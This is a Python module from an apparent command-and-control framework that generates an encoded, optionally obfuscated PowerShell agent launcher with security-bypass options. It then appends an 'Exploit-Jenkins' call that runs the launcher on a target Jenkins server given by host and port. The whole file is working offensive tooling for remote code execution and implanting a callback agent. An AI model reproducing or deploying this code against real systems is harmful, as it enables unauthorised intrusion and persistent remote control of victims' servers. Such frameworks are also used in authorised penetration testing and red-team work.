from simaptic.server.common import helpers
from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        # staging options
        listener_name = params["Listener"]
        user_agent = params["UserAgent"]
        proxy = params["Proxy"]
        proxy_creds = params["ProxyCreds"]
        launcher_obfuscate = params["Obfuscate"]
        launcher_obfuscate_command = params["ObfuscateCommand"]

        # generate the launcher code
        launcher = context.main_menu.stagergenv2.generate_launcher(
            listener_name=listener_name,
            language="powershell",
            encode=True,
            obfuscate=launcher_obfuscate,
            obfuscation_command=launcher_obfuscate_command,
            user_agent=user_agent,
            proxy=proxy,
            proxy_creds=proxy_creds,
            bypasses=params["Bypasses"],
        )

        if launcher == "":
            raise ModuleValidationException("Error in launcher command generation.")

        # Cmd = launcher
        print(helpers.color("Agent Launcher code: " + launcher))

        script_end = "\nExploit-Jenkins"
        script_end += " -Rhost " + str(params["Rhost"])
        script_end += " -Port " + str(params["Port"])
        script_end += ' -Cmd "' + launcher + '"'

        return context.finish(script_end)
